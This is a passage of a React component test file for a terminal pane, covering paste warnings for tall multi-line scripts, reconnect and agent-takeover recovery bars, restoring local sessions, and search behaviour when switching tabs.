    const session = makeSession({ sessionId: 's-tall', title: 'Linux Host' });
    useTerminalStore.setState({ sessions: [session] });

    const terminal = makeMockTerminal();
    Object.defineProperty(terminal, 'rows', { configurable: true, value: 24 });
    render(<TerminalPane activeSession={session} />);

    terminal.element?.querySelector('textarea')?.focus();
    const tallScript = Array.from({ length: 30 }, (_, index) => `echo line-${index + 1}`).join('\n');
    await userEvent.paste(tallScript);

    const dialog = await screen.findByRole('alertdialog');
    const tallNotice = dialog.querySelector('[data-terminal-paste-tall-notice]');
    expect(tallNotice).toBeInTheDocument();
    expect(tallNotice).toHaveAttribute('data-surface', 'soft');
    expect(tallNotice).toHaveTextContent('terminal.pasteWarning.exceedsViewportHeight');

    await userEvent.click(screen.getByRole('button', { name: 'common.cancel' }));
    await waitFor(() => expect(screen.queryByRole('alertdialog')).not.toBeInTheDocument());

    await userEvent.paste('echo line-1\necho line-2');
    const shortDialog = await screen.findByRole('alertdialog');
    expect(shortDialog.querySelector('[data-terminal-paste-tall-notice]')).not.toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'common.cancel' }));
    await waitFor(() => expect(screen.queryByRole('alertdialog')).not.toBeInTheDocument());

    Object.defineProperty(terminal.buffer, 'active', { configurable: true, value: { type: 'alternate' } });
    await userEvent.paste(tallScript);
    const altDialog = await screen.findByRole('alertdialog');
    expect(altDialog.querySelector('[data-terminal-paste-tall-notice]')).not.toBeInTheDocument();
  });

  it('shows a reconnect recovery bar when connected terminal input requires recovery without an active Agent lease', () => {
    makeMockTerminal();
    const session = makeSession({ status: 'connected', nativeRecoveryRequired: true });
    useTerminalStore.setState({ sessions: [session] });
    const { container, rerender } = render(<TerminalPane activeSession={session} />);

    const bar = container.querySelector('[data-terminal-recovery-bar]');
    expect(bar).toBeInTheDocument();
    expect(bar).toHaveTextContent('terminal.notice.inputRecoveryRequired');
    expect(screen.getByRole('button', { name: 'terminal.menu.reconnect' })).toBeEnabled();

    rerender(<TerminalPane activeSession={makeSession({ status: 'connected', nativeRecoveryRequired: false })} />);
    expect(container.querySelector('[data-terminal-recovery-bar]')).not.toBeInTheDocument();
  });

  it('allows Escape through to the terminal when foregroundHandoffActive is true', () => {
    const terminal = makeMockTerminal();
    const requestTakeover = setAgentLease({
      terminalOwned: true,
      waitingForUserAction: false,
    });
    const session = makeSession({
      status: 'connected',
      foregroundHandoffActive: true,
    });
    useTerminalStore.setState({ sessions: [session] });
    render(<TerminalPane activeSession={session} />);

    const keyHandlerCalls = vi.mocked(terminal.attachCustomKeyEventHandler).mock.calls;
    const keyHandler = keyHandlerCalls[keyHandlerCalls.length - 1]?.[0];
    expect(keyHandler).toBeDefined();

    const escapeEvent = new KeyboardEvent('keydown', { key: 'Escape', cancelable: true });
    expect(keyHandler?.(escapeEvent)).toBe(true);
    expect(requestTakeover).not.toHaveBeenCalled();
  });

  it('shows a foreground takeover bar for a started uncertain command without an active lease and invokes handoff IPC', async () => {
    const tauri = await import('@/lib/ipc/tauri');
    const handoffSpy = vi.spyOn(tauri, 'invokeHandoffUncertainForeground').mockResolvedValue(true);
    makeMockTerminal();
    const session = makeSession({
      status: 'connected',
      integrationState: 'ready',
      uncertainCommand: {
        agentSessionId: 'agent-1',
        operationId: 'op-1',
        startObserved: true,
      },
    });
    useTerminalStore.setState({ sessions: [session] });
    const { container, rerender } = render(<TerminalPane activeSession={session} />);

    const bar = container.querySelector('[data-terminal-recovery-bar]');
    expect(bar).toBeInTheDocument();
    expect(bar).toHaveTextContent('terminal.notice.foregroundProgramTakeoverRequired');
    const takeoverButton = screen.getByRole('button', { name: 'terminal.notice.takeoverInput' });
    await userEvent.click(takeoverButton);
    expect(handoffSpy).toHaveBeenCalledWith({
      sessionId: 's1',
      agentSessionId: 'agent-1',
      operationId: 'op-1',
    });

    // A degraded integration channel must fall back to the reconnect bar even if startObserved is true.
    rerender(
      <TerminalPane
        activeSession={makeSession({
          status: 'connected',
          integrationState: 'degraded',
          uncertainCommand: {
            agentSessionId: 'agent-1',
            operationId: 'op-1',
            startObserved: true,
          },
        })}
      />,
    );
    expect(screen.getByRole('button', { name: 'terminal.menu.reconnect' })).toBeEnabled();
    expect(screen.queryByRole('button', { name: 'terminal.notice.takeoverInput' })).toBeNull();

    // An unstarted uncertain command must show the reconnect bar instead of takeover.
    rerender(
      <TerminalPane
        activeSession={makeSession({
          status: 'connected',
          integrationState: 'ready',
          uncertainCommand: {
            agentSessionId: 'agent-1',
            operationId: 'op-2',
            startObserved: false,
          },
        })}
      />,
    );
    expect(screen.getByRole('button', { name: 'terminal.menu.reconnect' })).toBeEnabled();
    expect(screen.queryByRole('button', { name: 'terminal.notice.takeoverInput' })).toBeNull();
    handoffSpy.mockRestore();
  });

  it('does not add outer left padding outside the xterm host so alternate-screen edge backgrounds reach the left edge', () => {
    const session = makeSession({ status: 'connected', currentDirectory: '/srv' });
    useTerminalStore.setState({ sessions: [session] });
    const { container } = render(<TerminalPane activeSession={session} />);

    const measureHost = container.querySelector<HTMLElement>('[data-terminal-measure-session="s1"]');
    expect(measureHost).toBeInTheDocument();
    const surfaceWrapper = measureHost?.parentElement;
    expect(surfaceWrapper).toBeInTheDocument();
    expect(surfaceWrapper?.className).not.toMatch(/\bpl-\S+/);
  });

  it('auto-starts a restored local session only when visible and after any pending restored split layout settles', async () => {
    const tauri = await import('@/lib/ipc/tauri');
    const createLocalSpy = vi.spyOn(tauri, 'invokeCreateLocalSession').mockResolvedValue({
      sessionId: 'live-local-1',
      title: 'zsh',
      host: 'local',
      port: 0,
      username: 'alice',
    });
    onTestFinished(() => createLocalSpy.mockRestore());

    const restoredLocal = makeSession({
      sessionId: 'restored-local-1',
      title: 'zsh',
      host: 'local',
      port: 0,
      username: 'alice',
      status: 'disconnected',
      pendingLocalRestore: true,
      currentDirectory: '/Users/alice/project',
      localProfile: 'shellSpanBash',
    });
    useTerminalStore.setState({
      sessions: [restoredLocal],
      activeSessionId: restoredLocal.sessionId,
      restoredLayout: {
        kind: 'split',
        orientation: 'horizontal',
        first: { kind: 'group', id: 'first', sessionIds: ['restored-local-1'], activeSessionId: 'restored-local-1' },
        second: { kind: 'group', id: 'second', sessionIds: ['other'], activeSessionId: 'other' },
      },
    });

    // Hidden pane must not auto-start.
    const { rerender } = render(<TerminalPane activeSession={restoredLocal} isVisible={false} />);
    expect(createLocalSpy).not.toHaveBeenCalled();

    // Visible pane with pending restoredLayout waits until Terminal applies the split layout.
    rerender(<TerminalPane activeSession={restoredLocal} isVisible />);
    expect(createLocalSpy).not.toHaveBeenCalled();

    // Once restoredLayout clears, visible restored local session starts automatically.
    act(() => {
      useTerminalStore.getState().clearRestoredLayout();
    });
    await waitFor(() => {
      expect(createLocalSpy).toHaveBeenCalledWith(
        120,
        30,
        undefined,
        undefined,
        'shellSpanBash',
        '/Users/alice/project',
      );
    });
  });

  it('does not flash the warning reconnecting badge while a restored local session is starting', () => {
    const startingRestoredLocal = makeSession({
      sessionId: 'restored-local-1',
      title: 'zsh',
      host: 'local',
      port: 0,
      username: 'alice',
      status: 'connecting',
      reconnecting: true,
      pendingLocalRestore: true,
    });
    render(<TerminalPane activeSession={startingRestoredLocal} isVisible />);
    expect(screen.queryByRole('status', { name: 'terminal.notice.reconnectingLabel' })).toBeNull();
  });

  it('does not run an open search query against the newly selected tab when switching sessions in the same pane', () => {
    const firstTerminal = makeMockTerminal();
    const firstController = (firstTerminal as typeof firstTerminal & {
      __controller: Pick<TerminalController, 'searchAddon'>;
    }).__controller;
    const secondTerminal = makeMockTerminal();
    const secondController = (secondTerminal as typeof secondTerminal & {
      __controller: Pick<TerminalController, 'searchAddon'>;
    }).__controller;
    const firstFindNext = vi.spyOn(firstController.searchAddon, 'findNext');
    const secondFindNext = vi.spyOn(secondController.searchAddon, 'findNext');

    (terminalRegistry.get as ReturnType<typeof vi.fn>).mockImplementation((sessionId: string) => (
      sessionId === 's1' ? firstController : secondController
    ));

    const { rerender } = render(<TerminalPane activeSession={makeSession({ sessionId: 's1' })} isActive isVisible />);
    act(() => document.dispatchEvent(new CustomEvent('shellspan:find-terminal')));
    const input = screen.getByPlaceholderText('terminal.search.placeholder');
    fireEvent.change(input, { target: { value: 'error' } });
    expect(firstFindNext).toHaveBeenCalledWith('error', expect.any(Object));

    secondFindNext.mockClear();
    rerender(<TerminalPane activeSession={makeSession({ sessionId: 's2' })} isActive isVisible />);

    expect(screen.queryByPlaceholderText('terminal.search.placeholder')).toBeNull();
    expect(secondFindNext).not.toHaveBeenCalled();
  });
});
